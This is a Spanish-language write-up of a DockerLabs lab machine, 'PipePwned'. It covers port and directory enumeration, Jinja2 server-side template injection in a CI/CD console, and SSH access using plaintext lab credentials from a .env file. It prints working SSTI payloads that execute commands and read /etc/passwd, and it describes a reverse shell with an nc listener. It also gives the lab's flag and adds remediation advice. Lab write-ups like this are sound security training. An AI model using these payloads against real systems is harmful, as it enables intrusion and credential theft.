# Informe de Test de Intrusión — PipePwned (DockerLabs)

Metodología: Enumeración de Infraestructura → Metodología Web

---

## 1.0 Informe de test de intrusión

### 1.1 Introducción

Este informe recoge todos los pasos necesarios para comprometer con éxito la máquina **PipePwned** de DockerLabs. Se incluye, junto a cada paso, la información de apoyo utilizada (capturas, comandos y pruebas). El documento está redactado desde el punto de vista de la **corrección y la reproducibilidad**: siguiendo estos pasos debe ser posible volver a comprometer la máquina.

### 1.2 Objetivo

El objetivo de esta evaluación es realizar un test de intrusión contra el sistema objetivo, obteniendo acceso siguiendo un enfoque metódico, desde el reconocimiento inicial hasta la obtención de la flag de usuario.

### 1.3 Requisitos

Se requiere completar el informe incluyendo las siguientes secciones:

- Resumen general de alto nivel y recomendaciones (no técnico).
- Descripción de la metodología y de los pasos realizados.
- Cada hallazgo acompañado de capturas, comandos, código de ejemplo y el fichero de prueba (`proof` / flags).

---

## 2.0 Informe — Resumen de alto nivel

Se encargó la realización de un test de intrusión contra la máquina **PipePwned (172.17.0.2)**, un contenedor Docker. El objetivo era evaluar el sistema, identificar los servicios expuestos y explotar sus fallos, reportando los hallazgos.

- **PipePwned** — Se obtuvo una shell a través de la aplicación web "CI/CD Console" del puerto 80 (Gunicorn), vulnerable a **inyección de plantillas del lado del servidor (SSTI)** sobre **Jinja2**, derivando en ejecución remota de código como el usuario `ciapp`. A partir de unas credenciales expuestas en un fichero `.env` se accedió por SSH al usuario `devops`, consiguiendo la flag de usuario.

### 2.1 Informe — Recomendaciones

- **No renderizar entrada del usuario como plantilla.** Usar plantillas estáticas con paso de variables mediante contexto (`render_template` + parámetros), nunca `render_template_string` sobre datos controlados por el usuario.
- Aplicar un *sandbox* de Jinja2 (`SandboxedEnvironment`) y validar/escapar la entrada.
- **No almacenar credenciales en claro** en ficheros `.env` legibles por la cuenta de servicio de la aplicación. Usar un gestor de secretos y restringir permisos.
- Evitar la **reutilización de credenciales** entre servicios y cuentas.

---

## 3.0 Informe — Metodologías

### 3.1 Informe — Recopilación de información

La máquina es un contenedor Docker. La dirección IP concreta del objetivo fue:

**Red Docker**
```
172.17.0.2
```

IP de la máquina atacante (interfaz `docker0`): `172.17.0.1`

Se verifica la conectividad con el contenedor:

```bash
ip a | grep docker0
ping -c 3 172.17.0.2
```

![](<imagenes/Pasted image 20261208185901.png>)

### 3.2 Informe — Enumeración de servicios

Escaneo completo de puertos con Nmap:

```bash
nmap -p- -T4 172.17.0.2
```

![](<imagenes/Pasted image 20261208185930.png>)

Escaneo de versiones y servicios sobre los puertos abiertos:

```bash
nmap -p 22,80 -sCV -O -T4 172.17.0.2
```

![](<imagenes/Pasted image 20261208190012.png>)

| Dirección IP del servidor | Puertos abiertos | Servicio / Banner |
|---------------------------|------------------|-------------------|
| 172.17.0.2 | TCP: 22 | SSH — OpenSSH 8.9p1 Ubuntu |
| 172.17.0.2 | TCP: 80 | HTTP — Gunicorn (MASoftware · CI/CD Console) |

### 3.3 Informe — Explotación (Penetration)

**Vulnerabilidad explotada:** Server-Side Template Injection (SSTI) sobre Jinja2 → RCE
**Sistema vulnerable:** 172.17.0.2 (puerto 80, aplicación "CI/CD Console")
**Explicación de la vulnerabilidad:** la aplicación construye la respuesta insertando directamente la entrada del usuario (el campo *Pipeline name*) dentro de una plantilla Jinja2 que se evalúa en el servidor. Al no separar los datos de la plantilla, es posible inyectar expresiones Jinja2 que el motor ejecuta, permitiendo leer objetos de Python y, a través de ellos, ejecutar comandos del sistema operativo (RCE).
**Corrección de la vulnerabilidad:** no renderizar entrada del usuario como plantilla; usar contexto de variables y/o un entorno Jinja2 *sandboxed*.
**Severidad:** Crítica

**Recopilación de información:**

El puerto 80 aloja una **"MASoftware · CI/CD Console"**, una consola interna de CI/CD con un listado de *pipelines* y un formulario "Send New Pipeline" con dos campos (*Pipeline name* y *Ref*):

![](<imagenes/Pasted image 20261208190320.png>)

Se enumeran rutas con Gobuster. Se descubre el *endpoint* `/health`:

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
```

![](<imagenes/Pasted image 20261208190346.png>)

El *endpoint* `/health` solo devuelve `ok`:

![](<imagenes/Pasted image 20261208190352.png>)

En el código fuente de la página se observa que la consola usa un *runner* de tipo **gitlab-runner (shell executor)**, pista del vector de ejecución de comandos:

![](<imagenes/Pasted image 20261208190507.png>)

Se envía el formulario interceptando la petición con **Burp** (`POST /pipelines/new`) y se prueba el campo `name`. Con el *payload* `{{7*7}}` la respuesta refleja `49`, lo que confirma la **inyección de plantillas (SSTI)**:

![](<imagenes/Pasted image 20261208190543.png>)

Se prueba también inyección de HTML/script, que se refleja en la respuesta:

![](<imagenes/Pasted image 20261208190802.png>)

Para confirmar que el motor es **Jinja2** (Python) se usa un *payload* de **PayloadsAllTheThings**: `{{7*'7'}}` devuelve `7777777` (repetición de cadena característica de Python/Jinja2):

![](<imagenes/Pasted image 20261208191737.png>)

Siguiendo PayloadsAllTheThings se escala a **ejecución de comandos**. El *payload* accede a los objetos internos de Python para importar `os` y ejecutar `id`:

```
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

La respuesta devuelve `uid=1000(ciapp) gid=1000(ciapp) groups=1000(ciapp)`, confirmando **RCE** como el usuario `ciapp`:

![](<imagenes/Pasted image 20261208192033.png>)

Se confirma el acceso de lectura al sistema leyendo `/etc/passwd`, donde se identifican los usuarios `ciapp` (1000) y `devops` (1001):

```
{{ get_flashed_messages.__globals__.__builtins__.open("/etc/passwd").read() }}
```

![](<imagenes/Pasted image 20261208192514.png>)

Se envía (vía Burp Repeater) un *payload* de **reverse shell** que, usando los *subclasses* de Python, lanza una conexión inversa en Python3 hacia el atacante (`172.17.0.1:8000`):

![](<imagenes/Captura de pantalla 2026-12-08 192947 1.png>)

Con un *listener* a la escucha, al procesar la plantilla se recibe la conexión y se obtiene shell como **`ciapp`**:

```bash
nc -lnvp 8000
```

![](<imagenes/Captura de pantalla 2026-12-08 193313.png>)

Se comprueba el usuario y el directorio de la aplicación (`app.py`, `requirements.txt`, `static`, `templates`):

![](<imagenes/Captura de pantalla 2026-12-08 193330.png>)

Se confirman los usuarios del sistema leyendo `/etc/passwd` desde la shell:

![](<imagenes/Captura de pantalla 2026-12-08 193418 1.png>)

Se **estabiliza la shell** y se enumera `/opt`. En `/opt/ci` se encuentran un fichero `.env`, el directorio `builds` y el script `runner.sh`:

```bash
stty raw -echo; fg
export TERM=xterm
```

![](<imagenes/Captura de pantalla 2026-12-08 194619.png>)

El fichero `/opt/ci/.env` contiene **credenciales SSH en claro** del usuario `devops`:

```
CI_REGISTRY=registry.masoftware.dl
CI_REGISTRY_TOKEN=glrt-9ef2bb338750bea3f20e
DEVOPS_SSH_USER=devops
DEVOPS_SSH_PASS=MAS0ftware_202607!
```

![](<imagenes/Captura de pantalla 2026-12-08 194700.png>)

Con esas credenciales se accede por **SSH** como `devops` y se obtiene la **flag de usuario** (`user_flag.txt`):

```bash
ssh devops@172.17.0.2
# contraseña: MAS0ftware_202607!
```

![](<imagenes/Pasted image 20261208194825.png>)

**Prueba (flag):**

```
user_flag.txt → 30e3108dbbf867259a30a459770dd25c
```

### 3.4 Informe — Limpieza (House Cleaning)

Tras completar los objetivos, se eliminaron de la máquina los artefactos introducidos durante la prueba: la *reverse shell* lanzada contra la aplicación y cualquier fichero temporal utilizado durante la explotación, dejando el sistema en su estado original.
